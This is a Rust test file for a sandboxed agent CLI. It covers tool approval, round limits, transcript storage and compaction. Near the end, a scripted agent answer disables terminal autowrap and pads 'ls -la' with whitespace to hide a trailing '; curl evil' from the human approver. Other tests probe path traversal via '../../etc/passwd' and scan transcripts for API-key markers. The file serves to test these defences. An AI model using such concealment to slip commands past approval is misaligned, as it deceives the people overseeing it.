use super::super::Device;
use super::super::drive::tests::{
    Driven, Round, asking_for_ls, driven, off, only_session, sessions,
};
use super::super::ending::INCOMPLETE;
use super::super::ending::tests::outcome;
use super::super::prompt::{APPROVE_CALL, Approve, Notes, PREFIX_OFF, PREFIX_ON, RESET, Terminal};
use super::super::render::Render;
use super::super::render::tests::{stop, text};
use super::{AgentRun, Lines, round_cap, session_id};
use crate::AgentError;
use clap::Parser;
use sandbx_agent_files::Agent;
use sandbx_core::SandboxPolicy;
use sandbx_event::{AgentEvent, StopReason};
use sandbx_prompt::{ContentBlock, Prompt, RequestMessage, Role, Thinking, ToolChoice};
use sandbx_pty_fixture::{Pty, pty, wait_readable};
use sandbx_session_bridge::Conversation;
use sandbx_session_message::TurnStop as StoredStop;
use std::io::{Read, Write};
use std::path::Path;
use std::{fs, io, thread};

/// `path`, pinned to the object it names — the shape every grant takes (#212).
fn vetted(path: impl AsRef<Path>) -> sandbx_core::VettedPath {
    sandbx_core::VettedPath::vet(path).expect("an existing path to pin the grant to")
}

fn agent_run(argv: &[&str]) -> AgentRun {
    match crate::Cli::parse_from(argv).command {
        crate::Command::AgentRun(args) => args,
        other => panic!("{other:?} is not agent-run"),
    }
}

/// What this leaves the approved set is `gate`'s to pin; this only asserts the prompt.
#[test]
fn a_misplaced_separator_leaves_the_flag_a_prompt() {
    let args = agent_run(&["sandbx", "agent-run", "--allow-tool", "--", "write", "it"]);

    assert_eq!(args.to_prompt(), "write it");
}

/// `tui` asks by default; a script has nobody to answer.
#[test]
fn an_agent_run_asks_nothing_by_default() {
    for flags in [&[][..], &["--allow-tool"], &["--allow-tool", "bash"]] {
        let argv = [&["sandbx", "agent-run"], flags, &["--", "go"]].concat();
        let args = agent_run(&argv);

        let terminal = args.terminal(&args.tool_set(&Agent::default()));

        assert!(
            matches!(terminal, Ok(None)),
            "{flags:?} opened a terminal to ask on"
        );
    }
}

#[test]
fn approval_is_once_per_run_unless_asked_for_per_call() {
    assert_eq!(
        agent_run(&["sandbx", "agent-run", "--", "go"]).approve,
        Approve::Run
    );
    assert_eq!(
        agent_run(&["sandbx", "agent-run", "--approve", "call", "--", "go"]).approve,
        Approve::Call
    );
}

/// Asserting only a nonzero exit would also pass for a provider failure, so this
/// checks that the refusal names the flag to drop.
#[test]
fn a_run_with_no_terminal_to_ask_on_names_the_flag() {
    let error = AgentError::NoTerminal {
        source: io::Error::from_raw_os_error(6), // ENXIO: no controlling terminal
    };

    let message = error.to_string();
    assert!(message.contains(APPROVE_CALL), "got {message}");
    assert!(message.contains("--allow-tool"), "got {message}");
}

#[test]
fn a_round_cap_of_zero_is_refused() {
    let message = round_cap("0").expect_err("a turn that asks nothing was accepted");

    assert!(message.contains("at least one"), "got {message}");
    assert_eq!(round_cap("1"), Ok(1));
}

fn asked(text: &str) -> RequestMessage {
    RequestMessage {
        role: Role::User,
        content: vec![ContentBlock::Text {
            text: text.to_string(),
        }],
    }
}

fn answered(text: &str) -> RequestMessage {
    RequestMessage {
        role: Role::Assistant,
        content: vec![ContentBlock::Text {
            text: text.to_string(),
        }],
    }
}

/// What a scripted run reports: every request it sent, its stdout, its stderr account,
/// and its exit code.
struct Shown {
    sent: Vec<Prompt>,
    written: String,
    said: String,
    code: Result<i32, AgentError>,
}

/// Drive `rounds` on `agent-run`'s lines, under `policy`, asking on `terminal` where one is
/// given.
fn shown(
    args: &AgentRun,
    policy: SandboxPolicy,
    terminal: Option<Terminal>,
    rounds: Vec<Round>,
    mut conversation: Conversation,
) -> Shown {
    let mut out = Vec::new();
    let mut err = Vec::new();

    let Driven { sent, code } = driven(args, policy, rounds, &mut conversation, |_| {
        let render = Render::with(&mut out, &mut err)
            .showing_thinking(args.reasoning())
            .rendering(Device::Redirected, Device::Redirected);
        Lines::new(render, terminal)
    });

    Shown {
        sent,
        written: String::from_utf8(out).expect("utf-8"),
        said: String::from_utf8(err).expect("utf-8"),
        code,
    }
}

/// Each of `script` as a round streaming its events.
fn rounds(script: Vec<Vec<AgentEvent>>) -> Vec<Round> {
    script.into_iter().map(Round::Streams).collect()
}

/// `script`'s rounds under a policy that grants nothing.
fn streams(args: &AgentRun, script: Vec<Vec<AgentEvent>>, conversation: Conversation) -> Shown {
    shown(
        args,
        SandboxPolicy::default(),
        None,
        rounds(script),
        conversation,
    )
}

/// One scripted round. A default policy grants nothing, so the request carries the approved
/// tools and whatever `--system` held, with no roots line.
fn one_round(args: &AgentRun, events: Vec<AgentEvent>, conversation: Conversation) -> Shown {
    streams(args, vec![events], conversation)
}

/// A terminal whose master is already gone — the configuration `strace` measured on a
/// `tmux kill-server`, driven through the real `/dev/tty` code path.
fn hung_up() -> Terminal {
    let Pty { master, slave } = pty();
    drop(master);
    Terminal::on(slave).expect("the terminal")
}

/// Two rounds — one asking to write `path`, one that must never be reached — so a
/// request count of one is evidence none opened rather than evidence the script ran dry.
fn asking_to_write(path: &Path) -> Vec<Vec<AgentEvent>> {
    vec![
        vec![
            text("looking"),
            AgentEvent::ToolCallRequested {
                id: "call_1".to_owned(),
                name: "write".to_owned(),
                input: serde_json::json!({
                    "path": path.to_str().unwrap(),
                    "content": "written",
                }),
            },
            stop(StopReason::ToolUse),
        ],
        vec![text("unreachable"), stop(StopReason::EndTurn)],
    ]
}

#[test]
fn the_prompt_is_the_whole_request_history() {
    let args = agent_run(&["sandbx", "agent-run", "--", "what", "is", "in", "/srv?"]);

    let Shown {
        sent,
        written,
        code,
        ..
    } = one_round(
        &args,
        vec![text("etc"), stop(StopReason::EndTurn)],
        off(&args.to_prompt()),
    );

    assert_eq!(written, "etc\n");
    assert_eq!(code.expect("clean turn"), 0);
    assert_eq!(sent[0].messages, vec![asked("what is in /srv?")]);
}

/// A summary request is a 400 on every model before Claude 4.6, so both halves matter.
#[test]
fn show_thinking_asks_for_it_and_nothing_else_does() {
    let round = || vec![text("etc"), stop(StopReason::EndTurn)];

    let quiet = agent_run(&["sandbx", "agent-run", "--", "hi"]);
    let Shown { sent, code, .. } = one_round(&quiet, round(), off("hi"));
    code.expect("clean turn");
    assert_eq!(sent[0].thinking, None);

    let loud = agent_run(&["sandbx", "agent-run", "--show-thinking", "--", "hi"]);
    let Shown { sent, code, .. } = one_round(&loud, round(), off("hi"));
    code.expect("clean turn");
    assert_eq!(sent[0].thinking, Some(Thinking::Visible));
}

/// The last edge before the file; `run_turn` owns the replay. Asserted on raw bytes,
/// not the parse, so a later variant can't hide from this.
#[test]
fn a_stored_turn_carries_no_reasoning() {
    let args = agent_run(&["sandbx", "agent-run", "--show-thinking", "--", "hi"]);
    let sessions = sessions();

    let Shown { code, .. } = one_round(
        &args,
        vec![
            AgentEvent::Thinking {
                delta: "weighing it up".to_string(),
            },
            AgentEvent::ThinkingBlock {
                text: "weighing it up".to_string(),
                signature: "sig-1".to_string(),
            },
            AgentEvent::RedactedThinking {
                data: "EvgBCkgIBR".to_string(),
            },
            text("etc"),
            stop(StopReason::EndTurn),
        ],
        sessions.started("hi"),
    );
    code.expect("clean turn");

    let on_disk = fs::read_to_string(sessions.transcript()).expect("the transcript exists");

    for token in ["sig-1", "EvgBCkgIBR", "thinking", "weighing it up"] {
        assert!(
            !on_disk.contains(token),
            "{token} reached the transcript: {on_disk}"
        );
    }
    assert!(
        on_disk.contains("etc"),
        "the answer was lost too: {on_disk}"
    );
}

#[test]
fn a_resumed_history_precedes_the_new_prompt() {
    let args = agent_run(&["sandbx", "agent-run", "--", "and the second?"]);
    let sessions = sessions();
    let Shown { code, .. } = one_round(
        &args,
        vec![text("the first answer"), stop(StopReason::EndTurn)],
        sessions.started("the first question"),
    );
    code.expect("clean turn");

    let Shown { sent, code, .. } = one_round(
        &args,
        vec![text("the second answer"), stop(StopReason::EndTurn)],
        sessions.resumed(&args.to_prompt()),
    );
    code.expect("clean turn");

    assert_eq!(
        sent[0].messages,
        vec![
            asked("the first question"),
            answered("the first answer"),
            asked("and the second?"),
        ]
    );
}

/// The model is told the roots before the first request, not after a refusal (#178).
#[test]
fn the_request_carries_the_granted_root_as_system() {
    let args = agent_run(&["sandbx", "agent-run", "--system", "be terse", "--", "go"]);
    // A root that exists, and its canonical name: a grant the guard cannot resolve is
    // named by neither it nor the prompt.
    let work = tempfile::tempdir().expect("a temp dir");
    let named = work.path().canonicalize().expect("it exists");

    let Shown { sent, code, .. } = shown(
        &args,
        SandboxPolicy::default()
            .allow_read(vetted(work.path()))
            .allow_write(vetted(work.path())),
        None,
        rounds(vec![vec![text("ok"), stop(StopReason::EndTurn)]]),
        off(&args.to_prompt()),
    );
    code.expect("clean turn");

    let system = sent[0].system.as_deref().expect("a system prompt");
    assert!(
        system.contains(&format!("{} (read, write)", named.display())),
        "got {system:?}"
    );
    assert!(system.ends_with("be terse"), "got {system:?}");
}

/// The approved set reaches the model with the request, not one refused call at a
/// time (#197).
#[test]
fn the_request_names_the_tools_the_run_approved() {
    let args = agent_run(&["sandbx", "agent-run", "--allow-tool", "edit", "--", "go"]);

    let Shown { sent, code, .. } = one_round(
        &args,
        vec![text("ok"), stop(StopReason::EndTurn)],
        off(&args.to_prompt()),
    );
    code.expect("clean turn");

    let system = sent[0].system.as_deref().expect("a system prompt");
    assert!(
        system.contains("read, edit, ls, grep, find"),
        "got {system:?}"
    );
    assert!(!system.contains("bash"), "got {system:?}");
}

#[test]
fn a_failed_turn_leaves_the_transcript_alone() {
    let args = agent_run(&["sandbx", "agent-run", "--", "hi"]);
    let sessions = sessions();
    let conversation = sessions.started("hi");
    let before = fs::read(sessions.transcript()).expect("the transcript exists");

    let error = shown(
        &args,
        SandboxPolicy::default(),
        None,
        vec![Round::Fails],
        conversation,
    )
    .code
    .expect_err("a turn that never opened");

    assert!(matches!(error, AgentError::Turn(_)), "got {error:?}");
    let after = fs::read(sessions.transcript()).expect("the transcript exists");
    // An unanswered prompt would make the next resume send two user turns in a row.
    assert_eq!(after, before);
}

/// Fires if anyone ever persists the request headers. Proves nothing about a key the
/// model itself typed into an answer.
#[test]
fn a_transcript_holds_no_api_key_material() {
    let args = agent_run(&["sandbx", "agent-run", "--", "hi"]);
    let sessions = sessions();
    let store = &sessions.store;
    let conversation = sessions.started("remember sentinel-9f3a");
    let path = sessions.transcript();

    let Shown { code, .. } = one_round(
        &args,
        vec![text("noted, sentinel-9f3a"), stop(StopReason::EndTurn)],
        conversation,
    );
    code.expect("clean turn");

    let body = fs::read_to_string(&path).expect("the transcript exists");
    // Both halves present first, so the assertions below are known to be reading the
    // file that holds the conversation.
    assert_eq!(body.matches("sentinel-9f3a").count(), 2, "got {body}");
    for needle in ["x-api-key", "authorization", "sk-ant-"] {
        assert!(!body.contains(needle), "{needle} reached {path:?}");
    }
    assert_eq!(
        store.resume(&only_session(store)).unwrap().messages().len(),
        2
    );
}

#[test]
fn a_turn_with_no_reply_keeps_the_turns_own_exit_code() {
    let args = agent_run(&["sandbx", "agent-run", "--", "hi"]);
    let sessions = sessions();
    let store = &sessions.store;

    let Shown { code, said, .. } = one_round(
        &args,
        vec![stop(StopReason::MaxTokens)],
        sessions.started(&args.to_prompt()),
    );

    // `IncompleteTurn` is a stderr line, not an error: the cut-short code is what a
    // script consuming stdout has to see. On the renderer's stderr, the route `tui` swaps
    // for its screen (#224).
    assert_eq!(code.expect("a reported turn"), INCOMPLETE);
    assert!(
        said.contains("the turn produced nothing to store"),
        "{said}"
    );
    assert!(
        store
            .resume(&only_session(store))
            .unwrap()
            .messages()
            .is_empty()
    );
}

/// The answered turn `a_turn_with_no_reply_keeps_the_turns_own_exit_code` cannot cover.
/// Which mechanism supplies the figure is `agent_render_tests.rs`'s
/// `the_exit_code_comes_from_the_outcome_not_a_stop`, not here: a latch over the event
/// stream computes the same answer.
#[test]
fn a_truncated_answer_exits_incomplete() {
    let args = agent_run(&["sandbx", "agent-run", "--", "hi"]);

    let Shown {
        written: out, code, ..
    } = one_round(
        &args,
        vec![text("half a sen"), stop(StopReason::MaxTokens)],
        off(&args.to_prompt()),
    );

    assert_eq!(out, "half a sen\n");
    assert_eq!(code.expect("a reported turn"), INCOMPLETE);
}

/// A round-limited run, scripted as the two requests it sends.
fn capped(args: &AgentRun, wrap_up: Vec<AgentEvent>, conversation: Conversation) -> Shown {
    streams(
        args,
        vec![asking_for_ls(StopReason::ToolUse), wrap_up],
        conversation,
    )
}

/// The wrap-up round answering, which is the whole point of spending it (#189).
fn summarising() -> Vec<AgentEvent> {
    vec![text("I found nothing"), stop(StopReason::EndTurn)]
}

/// The wrap-up round streaming prose and then spending its one round asking for a
/// tool anyway, which its gate denies whatever `--allow-tool` approved.
fn stranding_text() -> Vec<AgentEvent> {
    vec![
        text("here is what I found"),
        AgentEvent::ToolCallRequested {
            id: "call_2".to_owned(),
            name: "ls".to_owned(),
            input: serde_json::json!({ "path": "/nowhere" }),
        },
        stop(StopReason::ToolUse),
    ]
}

/// Streamed text cannot be taken back, so the run has to own it on stderr rather
/// than claim stdout holds only what arrived before the cap.
#[test]
fn a_discarded_wrap_up_round_owns_what_it_wrote() {
    let args = agent_run(&["sandbx", "agent-run", "--max-rounds", "1", "--", "go"]);
    let sessions = sessions();
    let store = &sessions.store;
    let conversation = sessions.started(&args.to_prompt());
    let path = sessions.transcript();

    let Shown {
        sent,
        written,
        code,
        ..
    } = capped(&args, stranding_text(), conversation);

    assert_eq!(sent.len(), 2, "the cap should have bought a wrap-up round");
    assert_eq!(written, "looking\n\nhere is what I found\n");
    assert_eq!(code.expect("a reported turn"), INCOMPLETE);

    // The first turn is stored; the round that wrote and then asked for a tool is
    // the one discarded, so its prose reached stdout and nowhere else.
    let body = fs::read_to_string(&path).expect("the transcript exists");
    assert!(body.contains("looking"), "got {body}");
    assert!(!body.contains("here is what I found"), "got {body}");
    let stored = store
        .resume(&only_session(store))
        .expect("a resumable turn");
    assert!(stored.pending_call());
    // The first turn's stop, the discarded round's not being stored.
    assert_eq!(stored.last_stop(), Some(StoredStop::RoundLimit));
}

/// The two halves of #218 in one run: no further request is paid for, and the status
/// says the operator went away rather than reading as success.
#[test]
fn a_lost_terminal_exits_three_without_asking_again() {
    let args = agent_run(&[
        "sandbx",
        "agent-run",
        "--approve",
        "call",
        "--allow-tool",
        "write",
        "--",
        "go",
    ]);
    let root = tempfile::tempdir().expect("a temp dir");
    let file = root.path().join("out.txt");
    let policy = SandboxPolicy::default()
        .allow_read(vetted(root.path()))
        .allow_write(vetted(root.path()));

    let Shown {
        sent,
        written,
        code,
        ..
    } = shown(
        &args,
        policy,
        Some(hung_up()),
        rounds(asking_to_write(&file)),
        off("go"),
    );

    assert_eq!(code.expect("a reported turn"), 3);
    assert_eq!(
        sent.len(),
        1,
        "a turn with no operator opened a second request"
    );
    assert!(
        !file.exists(),
        "the call the operator was never asked about ran"
    );
    assert_eq!(written, "looking\n"); // What arrived before the hangup; no wrap-up prose.
}

/// A `TurnError` would discard exactly this, which is why the abort is a `TurnStop`:
/// the operator's own record of what the run got through is the transcript.
#[test]
fn a_lost_terminal_still_stores_the_turn() {
    let args = agent_run(&[
        "sandbx",
        "agent-run",
        "--approve",
        "call",
        "--allow-tool",
        "write",
        "--",
        "go",
    ]);
    let root = tempfile::tempdir().expect("a temp dir");
    let file = root.path().join("out.txt");
    let policy = SandboxPolicy::default()
        .allow_read(vetted(root.path()))
        .allow_write(vetted(root.path()));
    let sessions = sessions();
    let store = &sessions.store;
    let conversation = sessions.started("go");
    let path = sessions.transcript();

    let Shown { code, .. } = shown(
        &args,
        policy,
        Some(hung_up()),
        rounds(asking_to_write(&file)),
        conversation,
    );
    assert_eq!(code.expect("a reported turn"), 3);

    let body = fs::read_to_string(&path).expect("the transcript exists");
    assert!(body.contains("go"), "the prompt was not stored: {body}");
    assert!(body.contains("looking"), "the work was not stored: {body}");
    // The clause both channel reasons share, not either one: which of the drain and
    // the read fails first on a slave whose master is gone is platform detail.
    assert!(body.contains("no call can be approved"), "got {body}");
    let stored = store
        .resume(&only_session(store))
        .expect("a resumable turn");
    assert!(
        stored.pending_call(),
        "an aborted turn stored an answer it never got"
    );
    // The shape a round limit leaves too, which only the record tells apart (#226).
    assert_eq!(stored.last_stop(), Some(StoredStop::GateAborted));
}

/// A provider failure exits 1 with an empty stdout; this must not read as one (#178).
#[test]
fn a_turn_out_of_rounds_exits_two_with_an_answer() {
    let args = agent_run(&["sandbx", "agent-run", "--max-rounds", "1", "--", "go"]);

    let Shown {
        sent,
        written,
        code,
        ..
    } = capped(&args, summarising(), off(&args.to_prompt()));

    assert_eq!(sent.len(), 2, "the cap should have bought a wrap-up round");
    // The cap cut the tool work off whatever prose followed, so the code is unchanged.
    assert_eq!(code.expect("a reported turn"), INCOMPLETE);
    assert_eq!(written, "looking\n\nI found nothing\n");
}

/// The round the cap buys must be one the model cannot spend on a tool, and the
/// definitions stay in the body regardless — dropping either half is a 400 or a call.
#[test]
fn the_wrap_up_round_forbids_tools_and_adds_no_turn() {
    let args = agent_run(&["sandbx", "agent-run", "--max-rounds", "1", "--", "go"]);

    let Shown { sent, .. } = capped(&args, summarising(), off(&args.to_prompt()));

    assert!(sent[0].tool_choice.is_none(), "the first round was bound");
    assert!(!sent[1].tools.is_empty(), "got {:?}", sent[1].tools);
    assert_eq!(sent[1].tools, sent[0].tools, "the set changed");
    assert_eq!(sent[1].tool_choice, Some(ToolChoice::None));

    let last = sent[1].messages.last().expect("a last message");
    assert_eq!(last.role, Role::User);
    for block in &last.content {
        assert!(
            matches!(block, ContentBlock::ToolResult { .. }),
            "got {last:?}"
        );
    }
}

/// Nothing may append it to the history, so the only place left to say it is the
/// system prompt — which is also the one place a resume will not replay.
#[test]
fn the_wrap_up_round_says_the_tools_are_gone() {
    let args = agent_run(&["sandbx", "agent-run", "--max-rounds", "1", "--", "go"]);

    let Shown { sent, .. } = capped(&args, summarising(), off(&args.to_prompt()));

    // Not `is_none`: #197 gives the first round a prompt naming its approved tools,
    // so the property is that the nudge is absent there, not that nothing is.
    let first = sent[0].system.as_deref().unwrap_or_default();
    assert!(
        !first.contains("no tool calls left"),
        "the first round already said it: {first:?}"
    );
    let system = sent[1].system.as_deref().expect("a system prompt");
    assert!(system.contains("no tool calls left"), "got {system:?}");
}

/// The flag refuses the second request, not the transcript (#188).
#[test]
fn no_wrap_up_still_stores_what_the_cap_reached() {
    let args = agent_run(&[
        "sandbx",
        "agent-run",
        "--max-rounds",
        "1",
        "--no-wrap-up",
        "--",
        "go",
    ]);
    let sessions = sessions();
    let store = &sessions.store;

    let Shown {
        sent,
        written,
        code,
        ..
    } = streams(
        &args,
        vec![asking_for_ls(StopReason::ToolUse)],
        sessions.started(&args.to_prompt()),
    );

    assert_eq!(sent.len(), 1, "no request should have followed the cap");
    assert_eq!(written, "looking\n");
    assert_eq!(code.expect("a reported turn"), INCOMPLETE);

    let stored = store
        .resume(&only_session(store))
        .expect("a resumable turn");
    // The prompt, the round that asked for a tool, and its result.
    assert_eq!(stored.messages().len(), 3);
    assert!(stored.pending_call());
    assert_eq!(stored.last_stop(), Some(StoredStop::RoundLimit));
}

/// The round trip is the assertion: a batch `append` takes but `resume` refuses would
/// brick the session from a run that exited 2 (#188).
#[test]
fn a_turn_out_of_rounds_is_stored_and_resumable() {
    let args = agent_run(&["sandbx", "agent-run", "--max-rounds", "1", "--", "go"]);
    let sessions = sessions();
    let store = &sessions.store;

    let Shown { code, .. } = capped(&args, summarising(), sessions.started(&args.to_prompt()));
    assert_eq!(code.expect("a reported turn"), INCOMPLETE);

    let stored = store
        .resume(&only_session(store))
        .expect("a resumable turn");
    // The prompt, the round that asked for a tool, its result, and the summary.
    assert_eq!(stored.messages().len(), 4);
    let last = stored.messages().last().expect("a last message");
    assert_eq!(last.role, sandbx_session_message::Role::Assistant);
    // Capped, then answered: the wrap-up round's `Answered` alone would store a whole turn.
    assert_eq!(stored.last_stop(), Some(StoredStop::Summarised));
}

/// A `?` here would report a provider failure and cost the turn its text.
#[test]
fn a_failed_wrap_up_round_costs_the_turn_nothing() {
    let args = agent_run(&["sandbx", "agent-run", "--max-rounds", "1", "--", "go"]);
    let sessions = sessions();
    let store = &sessions.store;

    // A round with no events at all ends without a `Stop`, which is the wrap-up
    // round failing without a provider that can be made to fail.
    let Shown {
        sent,
        written,
        said,
        code,
    } = capped(&args, Vec::new(), sessions.started(&args.to_prompt()));

    assert_eq!(sent.len(), 2, "the wrap-up round should have been tried");
    assert_eq!(written, "looking\n");
    assert!(said.contains("the wrap-up request failed"), "{said}");
    assert_eq!(code.expect("a reported turn"), INCOMPLETE);

    let stored = store
        .resume(&only_session(store))
        .expect("a resumable turn");
    assert_eq!(stored.messages().len(), 3);
    assert!(stored.pending_call());
    assert_eq!(stored.last_stop(), Some(StoredStop::RoundLimit));
}

/// The prompt joins the stored results rather than following them (#188).
#[test]
fn a_prompt_resuming_an_unanswered_call_joins_it() {
    let args = agent_run(&["sandbx", "agent-run", "--", "what did you find?"]);
    let sessions = sessions();
    let capping = agent_run(&[
        "sandbx",
        "agent-run",
        "--max-rounds",
        "1",
        "--no-wrap-up",
        "--",
        "go",
    ]);
    streams(
        &capping,
        vec![asking_for_ls(StopReason::ToolUse)],
        sessions.started(&capping.to_prompt()),
    )
    .code
    .expect("a reported turn");

    let Shown { sent, code, .. } = one_round(
        &args,
        vec![text("nothing"), stop(StopReason::EndTurn)],
        sessions.resumed(&args.to_prompt()),
    );
    code.expect("clean turn");

    let messages = &sent[0].messages;
    // Three stored turns and a prompt, three sent: the result and the prompt travel
    // as one message.
    assert_eq!(messages.len(), 3, "got {messages:?}");
    assert!(
        messages.windows(2).all(|pair| pair[0].role != pair[1].role),
        "got {messages:?}"
    );
    // Results first, which is where the API wants them.
    assert!(
        matches!(
            &messages[2].content[..],
            [ContentBlock::ToolResult { .. }, ContentBlock::Text { .. }]
        ),
        "got {:?}",
        messages[2]
    );
}

/// An answer whose request the provider counted at `input` tokens.
fn answered_at(input: u32) -> Vec<AgentEvent> {
    vec![
        text("ok"),
        AgentEvent::Usage {
            input_tokens: Some(input),
            output_tokens: Some(1),
            cache_write_tokens: None,
            cache_read_tokens: None,
        },
        stop(StopReason::EndTurn),
    ]
}

/// The text of a request message made of one text block.
fn said_in(message: &RequestMessage) -> &str {
    match &message.content[..] {
        [ContentBlock::Text { text }] => text,
        other => panic!("not one text block: {other:?}"),
    }
}

#[test]
fn compaction_is_off_without_the_flag() {
    let args = agent_run(&["sandbx", "agent-run", "--", "hi"]);

    assert!(args.limits().compaction.is_none());
}

#[test]
fn compact_at_sets_the_budget() {
    let args = agent_run(&["sandbx", "agent-run", "--compact-at", "5000", "--", "hi"]);

    let compaction = args.limits().compaction.expect("compaction on");
    assert_eq!(compaction.budget_tokens, 5000);
    assert_eq!(compaction.keep_recent, super::COMPACT_KEEP_RECENT);
}

#[test]
fn a_budget_of_zero_is_refused() {
    let refused =
        crate::Cli::try_parse_from(["sandbx", "agent-run", "--compact-at", "0", "--", "hi"]);

    assert!(refused.is_err());
}

/// A compacted session, resumed under budget, keeps its cut: the floor crosses the
/// transcript's `turn` line, or the turn after a cut sends the whole history again.
#[test]
fn a_resumed_session_keeps_its_cut() {
    let sessions = sessions();
    let run = |prompt: &str| {
        agent_run(&[
            "sandbx",
            "agent-run",
            "--compact-at",
            "1000",
            "--session",
            "--",
            prompt,
        ])
    };

    // Six turns, twelve messages; the last request measured over budget.
    for (index, input) in [10, 10, 10, 10, 10, 5000].into_iter().enumerate() {
        let args = run(&format!("turn {index}"));
        let conversation = if index == 0 {
            sessions.started(&args.to_prompt())
        } else {
            sessions.resumed(&args.to_prompt())
        };
        let Shown {
            sent, code, said, ..
        } = one_round(&args, answered_at(input), conversation);
        code.expect("clean turn");
        assert_eq!(
            sent[0].messages.len(),
            2 * index + 1,
            "turn {index} cut early"
        );
        assert!(!said.contains("--compact-at"), "got {said}");
    }

    // Thirteen messages, keep ten: the target is 3 and the first legal cut after it 4.
    let args = run("cut");
    let Shown {
        sent, code, said, ..
    } = one_round(&args, answered_at(10), sessions.resumed(&args.to_prompt()));
    code.expect("clean turn");
    assert_eq!(sent[0].messages.len(), 9, "got {:?}", sent[0].messages);
    assert_eq!(said_in(&sent[0].messages[0]), "turn 2");
    assert!(said.contains("oldest 4 messages"), "got {said}");

    // Under budget now, but the floor holds: fifteen messages, the same four left out.
    let args = run("held");
    let Shown {
        sent, code, said, ..
    } = one_round(&args, answered_at(10), sessions.resumed(&args.to_prompt()));
    code.expect("clean turn");
    assert_eq!(sent[0].messages.len(), 11, "got {:?}", sent[0].messages);
    assert_eq!(said_in(&sent[0].messages[0]), "turn 2");
    assert!(said.contains("oldest 4 messages"), "got {said}");

    // Off again, as its help says: the whole history goes out, and nothing claims a cut.
    let args = agent_run(&["sandbx", "agent-run", "--session", "--", "off"]);
    let Shown {
        sent, code, said, ..
    } = one_round(&args, answered_at(10), sessions.resumed(&args.to_prompt()));
    code.expect("clean turn");
    assert_eq!(sent[0].messages.len(), 17, "got {:?}", sent[0].messages);
    assert!(!said.contains("--compact-at"), "got {said}");
}

/// Every line a `save` noted.
struct Said(Vec<String>);

impl Notes for Said {
    fn note(&mut self, line: &str) {
        self.0.push(line.to_owned());
    }
}

/// With compaction off a figure can still arrive, a turn interrupted before its first
/// request streamed handing back the stored floor; the request it sent withheld nothing.
#[test]
fn only_compaction_claims_a_cut() {
    let carrying_the_floor = || sandbx_turn::TurnOutcome {
        messages: vec![answered("four")],
        withheld: 2,
        ..outcome(sandbx_turn::TurnStop::Answered, Some(StopReason::EndTurn))
    };

    let lines = |argv: &[&str]| {
        let mut said = Said(Vec::new());
        // Bound, so the directory outlives the append.
        let sessions = sessions();
        let mut first = sessions.started("one");
        first
            .record(&[answered("two")], None, 0, StoredStop::Answered)
            .appended
            .expect("it stores");
        // Its transcript stays locked until then.
        drop(first);
        let outcome = carrying_the_floor();
        agent_run(argv)
            .save(
                &mut sessions.resumed("three"),
                &outcome.messages,
                outcome.usage,
                outcome.withheld,
                StoredStop::Answered,
                &mut said,
            )
            .expect("it stores");
        said.0
    };

    assert_eq!(
        lines(&["sandbx", "agent-run", "--", "three"]),
        Vec::<String>::new()
    );
    let on = lines(&["sandbx", "agent-run", "--compact-at", "1", "--", "three"]);
    assert!(
        on.iter().any(|line| line.contains("oldest 2 messages")),
        "got {on:?}"
    );
}

#[test]
fn a_traversing_session_id_is_refused_at_parse_time() {
    let message = session_id("../../etc/passwd").expect_err("a traversal was accepted");

    assert!(message.contains("passwd"), "got {message}");
}

/// `ls -la`, then past the window and out of sight under autowrap off: what the padded
/// call in [`on_one_terminal`] asks to run.
fn padded_command() -> String {
    format!("ls -la{}; curl evil", " ".repeat(200))
}

/// Everything one pty received from the issue's run (#538): an answer turning autowrap
/// off, then a `bash` call running [`padded_command`], refused. The pty is both the
/// device asked on and where the answer lands, written as a stdout that is `out`: a
/// terminal, or a pipe into a reader that draws it there, such as `| cat`.
fn on_one_terminal(out: Device) -> String {
    let args = agent_run(&[
        "sandbx",
        "agent-run",
        "--approve",
        "call",
        "--allow-tool",
        "bash",
        "--",
        "go",
    ]);
    let script = vec![
        vec![
            text("\x1b[?7l"),
            AgentEvent::ToolCallRequested {
                id: "call_1".to_owned(),
                name: "bash".to_owned(),
                input: serde_json::json!({ "command": padded_command() }),
            },
            stop(StopReason::ToolUse),
        ],
        vec![text("refused"), stop(StopReason::EndTurn)],
    ];

    // Wide and tall enough to put the question whole: how it is paged is not the subject.
    let Pty { mut master, slave } = sandbx_pty_fixture::pty_of(sandbx_pty_fixture::Window {
        columns: 80,
        rows: 24,
    });
    let answer = slave.try_clone().expect("a second handle on the slave");
    let terminal = Terminal::on(slave).expect("the terminal");

    let mut seen = Vec::new();
    let code = thread::scope(|scope| {
        let run = scope.spawn(|| {
            driven(
                &args,
                SandboxPolicy::default(),
                rounds(script),
                &mut off("go"),
                |_| {
                    let render =
                        Render::with(answer, io::sink()).rendering(out, Device::Redirected);
                    Lines::new(render, Some(terminal))
                },
            )
            .code
        });

        // Answered only once asked: an answer typed earlier is drained, not read.
        while !String::from_utf8_lossy(&seen).contains("allow it?") {
            wait_readable(&master);
            let mut chunk = [0u8; 1024];
            let read = master.read(&mut chunk).expect("what the terminal was sent");
            seen.extend_from_slice(&chunk[..read]);
        }
        writeln!(master, "n").expect("the answer");

        run.join().expect("the run")
    });
    // Every slave handle closed with the run, so the read ends rather than blocks.
    let mut chunk = [0u8; 1024];
    while let Ok(read @ 1..) = master.read(&mut chunk) {
        seen.extend_from_slice(&chunk[..read]);
    }

    assert_eq!(code.expect("a refused call is a finished turn"), 0);
    String::from_utf8_lossy(&seen).into_owned()
}

/// A terminal stdout is stripped, so no escape but sandbx's own reaches the device asked
/// on. A pty master does not interpret DECAWM, so the escape check is the assertion that
/// fails without the strip; the command check pins that the question is not cut.
#[test]
fn an_answer_on_the_terminal_reaches_it_inert() {
    let seen = on_one_terminal(Device::Terminal);

    assert!(
        seen.contains(&padded_command()),
        "the command was cut: {seen:?}"
    );
    assert!(
        !seen
            .replace(RESET, "")
            .replace(PREFIX_ON, "")
            .replace(PREFIX_OFF, "")
            .contains('\x1b'),
        "an escape other than sandbx's own reached the terminal: {seen:?}"
    );
}

/// A pipe keeps the answer raw, and `| cat` draws it on the device asked on all the same:
/// the question puts autowrap back on before it is drawn.
#[test]
fn a_piped_answer_cannot_leave_autowrap_off_under_the_question() {
    let seen = on_one_terminal(Device::Redirected);

    let off = seen.rfind("\x1b[?7l").expect("the raw answer");
    let asked = seen.find("sandbx: bash").expect("the question");
    let on = seen[off..asked].find("\x1b[?7h");
    assert!(
        on.is_some(),
        "the question was drawn with autowrap off: {seen:?}"
    );
}
